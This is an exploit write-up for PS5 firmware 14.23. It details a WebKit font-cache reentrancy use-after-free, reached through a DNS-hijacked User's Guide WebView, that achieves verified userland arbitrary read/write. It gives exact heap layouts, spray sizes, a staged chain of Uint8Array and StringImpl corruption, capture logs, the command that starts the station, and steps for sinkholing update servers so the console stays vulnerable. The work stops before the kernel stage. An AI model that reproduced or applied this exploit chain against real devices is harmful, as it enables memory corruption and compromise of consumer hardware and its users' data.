# PS5 14.23 WebKit userland R/W via `CSSSegmentedFontFace::fontRanges()` reentrancy

Status: **verified WebProcess userland arbitrary read/write**. Stopped here by
request; no kernel exploitation, debug settings, ELF loader, or persistence
work was performed.

- Date: 2026-12-16
- Target: PS5 on firmware **14.23** (`PlayStation 5/14.23`, WebKit 605.1.15,
  Safari 17.0)
- Entry: User's Guide WebView via the LAN recon station (DNS hijack +
  self-signed HTTPS)
- Working implementation: `recon/agent/phases/06_fontseg.js`, variant
  `sread2`
- Evidence: sanitized beacon excerpt in
  `recon/evidence/fontseg_arw_proof_20261216.jsonl` (full console captures are
  local-only because `recon/captures/` is gitignored)
- Evidence grades: exploit stages and beacon results below are **[M]**
  (measured on retail 14.23); source/layout references are **[S]** or **[R]**,
  as noted

## Summary

The exploit uses the upstream `CSSSegmentedFontFace::fontRanges()` reentrancy
use-after-free (fixed upstream in `425cd4e565`, absent from Sony's
WebKit-1400 source). A reentrant font request rehashes `m_cache`, freeing the
bucket array that the outer `fontRanges()` frame still holds as a `FontRanges&`.
The reclaim is first used to leak heap pointers and build a huge
`StringImpl` linear-read oracle, then to gain a controlled 16-byte write, and
finally to corrupt two `Uint8Array` objects in the WebProcess heap.

The final proof in the capture is:

```
FONTSEG_S3_META w=6|gid=0|obj=00332d68:00000010|len=4785070309114112|bo=68723622912|p3=003f4400:00000010
FONTSEG_S3_PICKB src=pregroom5|...|ptr=011f4b50:00000010|delta=14681936
FONTSEG_S3_ARW iVec2=14681952|before=0|after=90|marker0=82
FONTSEG_S2_RESULT ok=1|arw_probe=1|lens=00332d68:00000010|p3=003f4400:00000010|B=011f4b50:00000010
```

`before=0`, `after=90` (`0x5a`) shows a byte written through the corrupted
`Uint8Array` at the known stage-0 ArrayBuffer base, then read back through the
original `winView`. `marker0=82` (`0x52`) reads the marker byte at that base.
The result was emitted before the guide later ran out of memory.

## Root cause and trigger

`CSSSegmentedFontFace::fontRanges()` does:

1. Insert/find a `FontRanges` entry in `m_cache` and take a reference into the
   bucket array.
2. Call into `CSSFontAccessor::font()`. With `local(Arial)` this completes
   synchronously and resolves `FontFace.loaded`.
3. A `FontFace.prototype.then` getter re-enters `fontRanges()` at distinct
   canvas font sizes (percent sizes avoid eager metric computation). The
   nested request rehashes `m_cache`, freeing the bucket array backing the
   outer reference.
4. After the nested calls return, the outer frame calls `appendFont()` through
   the dangling `FontRanges&`, writing 16-byte `Range {from, to, accessor}`
   records into the freed bucket memory.

The exploit sprays the freed bucket array between the rehash and the outer
`appendFont()`, so the stale `Vector<Range,1>` fields point at a chosen target.

Relevant `FontRanges`/`Range` layout:

- Freed cache bucket allocation: 8 buckets × 104-byte `KeyValuePair` plus
  16-byte metadata = **848 bytes**; on PS5 bmalloc this maps to class 69,
  object size 896.
- `FontRanges` value offsets in the bucket array:
  `88, 192, 296, 400, 504, 608, 712, 816` (`88 + 104*b`).
- `Vector<Range,1>`: `m_buffer` at +0, `m_capacity` at +8, `m_size` at +12,
  inline storage at +16.
- `Range`: `from` u32 at +0, `to` u32 at +4, `Ref<FontAccessor>` at +8.

The CSS parser limits unicode-range endpoints to `0x10FFFF`, except that the
empty-ranges branch of `appendFont()` writes
`{from: 0, to: 0x7FFFFFFF, accessor}`.

## Exploitation stages in `sread2`

All stages are implemented in `recon/agent/phases/06_fontseg.js` under
`variant === 'sread2'`. Every risky stage is protected by the per-station-run
`localStorage`/cookie one-shot guard; restart the station for a fresh nonce.

### Stage 0 — known ArrayBuffer address and accessor leak

Family `RC0Fam` triggers the reentrancy with an `ArrayBuffer(848)` spray. The
outer `appendFont()` writes an inline `Range` into the reclaimed bucket memory.
Because the stale vector's `m_buffer` points to its inline storage, the write
leaks both:

- the array buffer backing-store base `B` (`self - (valueOffset + 16)`), and
- the fresh `CSSFontAccessor*` for that stage.

The capture used `B = 0x100089b800` and stage-0 accessor
`0x10007e2700`.

### Stage 1 — reclaim with a `StringImpl` spray

Family `RC1Fam` repeats the trigger after spraying 2,048 strings of 824
characters. The freed 848-byte bucket array is reclaimed by an 844-byte
`StringImpl` allocation. The outer `appendFont()` writes the `Range` into the
string's character tail and the stale vector fields overwrite the tail with
the inline `m_buffer` pointer, `m_capacity = 1`, `m_size = 1`. Scanning the
strings yields the reclaimed `StringImpl*` `S` and the stage-1 accessor.

Capture: `S = 0x1000b8bb80`, stage-1 accessor `0x10007e0600`.

### Stage 2 — arbitrary 16-byte write and linear-read oracle

Family `RC2Fam` is created with empty unicode ranges (`appendFont()` writes
`{0, 0x7FFFFFFF, accessor}`). The freed bucket is reclaimed by an
`ArrayBuffer(848)` spray whose eight candidate value slots contain fake
`Vector<Range,1>` fields:

- `m_buffer = S`
- `m_capacity = 1`, `m_size = 0`

The outer `appendFont()` therefore writes a `Range` over the `StringImpl`
header at `S`:

```
S+0x00 = 0                 # m_refCount
S+0x04 = 0x7fffffff        # m_length
S+0x08 = accessor2         # m_data8
```

`StringImpl` layout (`WTF/wtf/text/StringImpl.h`): `m_refCount` +0,
`m_length` +4, `m_data8`/`m_data16` +8, `m_hashAndFlags` +16. The hash/flags
word at +16 is not overwritten, so the string remains an 8-bit string.

The corrupted JS string `hitStr` now reports `length = 0x7fffffff` and
`charCodeAt(i)` reads the byte at `accessor2 + i` (the `range` write uses the
`FontAccessor*` as the string data pointer).

A 16-byte marker (`RC2MARK1` + `B` address) was written into the stage-0
buffer at `B`. Scanning `hitStr` at 8-byte offsets finds the marker and gives:

- `moff = B - accessor2`
- safe readable window `[accessor2, B + 848)`
- `accessor2 = B - moff`

Capture: `moff = 4872192`, `accessor2 = 0x10003f6000`, window ends at
`0x100089bb50`.

The oracle is used only with bounds checks against `[accessor2, B+848)`.

### View addrof with magic-marker arrays

Before any stage runs, the page creates four target views
(`new Uint8Array(new ArrayBuffer(64))`) and for each target view 505 small
arrays plus 85 large arrays containing JSValues in this layout:

```
slot 0: MAGIC_A (0x13572468)      # encoded int32 0xFFFE0000_13572468
slot 1: target view JSValue       # raw JSCell pointer
slot 2: MAGIC_B (0x24681357)
slot 3: MAGIC_C (0x31415926)
slot 4: group id
slot 5: unique array id into window.__rcTarget.arrs
```

The JSValue int32 encoding on JSVALUE64 is
`0xFFFE0000_xxxxxxxx`; object JSValues are raw cell pointers. The array
element storage (butterfly) lies inside the oracle window, so scanning the
oracle for the 32-byte magic pattern directly leaks:

- the target view cell address (slot 1),
- group id (slot 4),
- unique array id (slot 5) that maps back to the JS array object.

Capture:

- 1,667 magic matches total across 4 groups.
- Views:
  `gid0=0x1000332d68`, `gid1=0x1000332e08`, `gid2=0x1000332ea8`,
  `gid3=0x1000332f48`.
- Probe check:
  `beforeA=13572468|beforeSlot=00332d68:00000010|afterA=12345678|afterTag=fffe0000|afterSlot=00b04568:00000010`.
  Writing `probeArr[0]` and `probeArr[1]` changed the readable bytes at the
  recorded butterfly offset, confirming the mapping from array id to oracle
  memory.

### Pre-stage-3 view grooming

After stage 3, the string oracle is dead in this run:

```
FONTSEG_S3_POST len=0|mark=0|slot1=00000000:00000000
```

No further oracle reads or address leaks are possible after stage 3. This is
why view addresses are pre-groomed **before** the stage-3 trigger.

The page creates 16 batches × 512 `Uint8Array` views over one shared
`ArrayBuffer(64)` and samples the last view of each batch by assigning
`probeArr[1] = view` and reading the leaked pointer back through the oracle at
the recorded butterfly offset.

Capture samples (all above `accessor2` and later `p3`):

```
batch 0  views=512   sample=010361d0:00000010
batch 1  views=1024  sample=01028430:00000010
batch 2  views=1536  sample=0101e560:00000010
batch 3  views=2048  sample=010087c0:00000010
batch 4  views=2560  sample=010068f0:00000010
batch 5  views=3072  sample=011f4b50:00000010   <- chosen B (highest)
batch 6  views=3584  sample=011eec80:00000010
...
batch 15 views=8192  sample=01195d20:00000010
```

The lens view is chosen as the minimum-address view (`0x1000332d68`); the
highest pre-groom sample above the stage-3 accessor is kept as candidate `B`.
In this capture `B = 0x10011f4b50`.

### Stage 3 — corrupt a `Uint8Array` into a byte lens

The lens view is at `0x1000332d68`. A CSS face with two unicode ranges is
created:

```
unicode-range: U+0-0, U+100-10FFFF
```

The fake vector target is `T = lens + 8` with `m_capacity = 2`. The two
`appendFont()` writes produce:

```
T+0x00  = from0 (0)       -> lens+0x08 m_butterfly = 0
T+0x04  = to0   (0)
T+0x08  = accessor3       -> lens+0x10 m_vector = accessor3
T+0x10  = from1 (0x100)   -> lens+0x18 m_length = 0x0010ffff00000100
T+0x14  = to1   (0x10ffff)
T+0x18  = accessor3       -> lens+0x20 m_byteOffset = accessor3
```

`lens+0x28` (`m_mode`) remains `0x58` (`WastefulTypedArray`), which is
non-resizable/non-growable and uses the raw typed-array fields directly.

`JSArrayBufferView` layout used:

```
+0x00 JSCell header
+0x08 m_butterfly
+0x10 m_vector      (8 bytes)
+0x18 m_length      (8 bytes)
+0x20 m_byteOffset  (8 bytes)
+0x28 m_mode        (u8)
```

For mode `0x58`:

- `lens.length` returns `m_length`
- `lens.byteOffset` returns `m_byteOffset`
- indexed access uses `m_vector` directly (the byte offset is metadata; the
  vector pointer already points at the view base)

Reading back gives:

- `len3 = 4785070309114112` = `0x10ffff00000100`
- `bo3 = 68723622912` = `0x10003f4400` = `p3`

Thus `lens[i]` reads/writes byte `p3 + i` for non-negative indices. This is
already a byte read/write lens over `[p3, p3 + 0x10ffff00000100)`, but it
cannot reach objects below `p3` (including the lens itself).

### Full arbitrary R/W via a second view above `p3`

The pre-groom sample `B = 0x10011f4b50` satisfies `B >= p3`. The lens writes
`B`'s header byte-by-byte via `lens[(B+offset)-p3]`:

- `B+0x18` `m_length = 0x7fffffff`
- `B+0x20` `m_byteOffset = 0`
- `B+0x10` `m_vector` = chosen read/write base

Writing `B.m_vector = B` and reading `B[0..47]` through the ordinary JS view
confirmed the layout:

```
d0e8000000280801 088a1f0110000000 504b1f0110000000
ffffff7f00000000 0000000000000000 5800000000000000
```

- `+0x08` butterfly: `0x10011f8a08`
- `+0x10` vector: `0x10011f4b50`
- `+0x18` length: `0x7fffffff`
- `+0x20` byteOffset: `0`
- `+0x28` mode: `0x58`

Final ARW proof:

1. Lens writes `B.m_vector = 0x100089b800` (stage-0 buffer base).
2. `winView[800]` (original JS view over that buffer) reads `0`.
3. `B[800] = 0x5a` writes through the corrupted view.
4. `winView[800]` reads back `90` (`0x5a`); `B[0]` reads `82` (`0x52`, the
   stage-0 marker).

Because `B`'s header is always above `p3`, the lens can rewrite `B.m_vector`
to any 64-bit base at any time, and `B` provides byte read/write at
`base .. base + 0x7ffffffe`. This is userland process arbitrary read/write.

## Operational notes and OOM

- The console reports "memory ran out" after a longer time following the
  successful ARW result. The page deliberately retains many views, arrays,
  the corrupted huge-length string and the corrupted lens; the ARW proof is
  emitted synchronously before the OOM. **Close the User's Guide / return to
  the home screen** to tear down the WebProcess and reclaim memory.
- The later stage-3 trigger destroys the string oracle (`S3_POST len=0|mark=0`)
  and the huge view lens is left with `m_butterfly = 0`. Do not rely on the
  page staying healthy after the proof; treat it as one-shot.
- Restart the station for each fresh attempt. The one-shot guard is keyed to
  the station-run nonce; the station also assigns a new capture session per
  start.
- Station start used for the proof:

  ```sh
  sudo python3 recon/host/station.py --phase 06_fontseg --variant sread2
  ```

  Then open the User's Guide on the PS5 and let the guide page run.

- The station's DNS server is default-deny except for the guide hijack hosts
  and sinkholes `pc.ps5.update.playstation.net`, so the console stays on 14.23
  while the station is its resolver. Keep PS5 automatic firmware
  download/install and rest-mode auto-install off; never accept an update
  prompt.

## Capture landmarks

From the 2026-12-16 proof run (sanitized excerpt:
`recon/evidence/fontseg_arw_proof_20261216.jsonl`):

```
PHASE_START     phase=06_fontseg|variant=sread2|groom=0|spray=2048|sprayAt=4
FONTSEG_S2_EARLY        arrs=2020|target=1
FONTSEG_S0_META         ...|base_lo=0089b800|base_hi=00000010|acc_lo=007e2700|acc_hi=00000010
FONTSEG_S1_META         ...|self_lo=00b8bb80|self_hi=00000010|acc_lo=007e0600|acc_hi=00000010
FONTSEG_S2_ANCHOR       found=1|moff=4872192|acc2_lo=003f6000|acc2_hi=00000010|b_lo=0089b800|b_hi=00000010|magic=1667
FONTSEG_S2_VIEWMAP      who=s2|groups=4|hits=1667|lens=0:00332d68:00000010|max=3:00332f48:00000010
FONTSEG_S2_PROBE        beforeA=13572468|beforeSlot=00332d68:00000010|afterA=12345678|afterTag=fffe0000|afterSlot=00b04568:00000010
FONTSEG_S2_VGROOM       batch=5|views=3072|sample=011f4b50:00000010
FONTSEG_S3_META         w=6|gid=0|obj=00332d68:00000010|len=4785070309114112|bo=68723622912|p3=003f4400:00000010
FONTSEG_S3_POST         len=0|mark=0|slot1=00000000:00000000
FONTSEG_S3_PICKB        src=pregroom5|gid=-1|ptr=011f4b50:00000010|delta=14681936|arrId=-1|hitOff=3696136
FONTSEG_S3_BFIELDS      iLen=14681960|iBo=14681968|iVec=14681952|bLen=011f4b68:00000010
FONTSEG_S3_BHEAD        hex=d0e8000000280801088a1f0110000000504b1f0110000000ffffff7f0000000000000000000000005800000000000000
FONTSEG_S3_ARW          iVec2=14681952|before=0|after=90|marker0=82
FONTSEG_S2_RESULT       ok=1|arw_probe=1|lens=00332d68:00000010|p3=003f4400:00000010|B=011f4b50:00000010
```

## Scope and stop state

- Proven: WebProcess userland byte-level arbitrary read/write on PS5
  **14.23** via the guide WebView.
- Not done: kernel read/write, sandbox escape, Debug Settings, ELF loader,
  native syscall chain, persistence, or updates to game/firmware state.
- The requested stop condition (userland R/W) was reached; work stopped before
  any kernel stage.
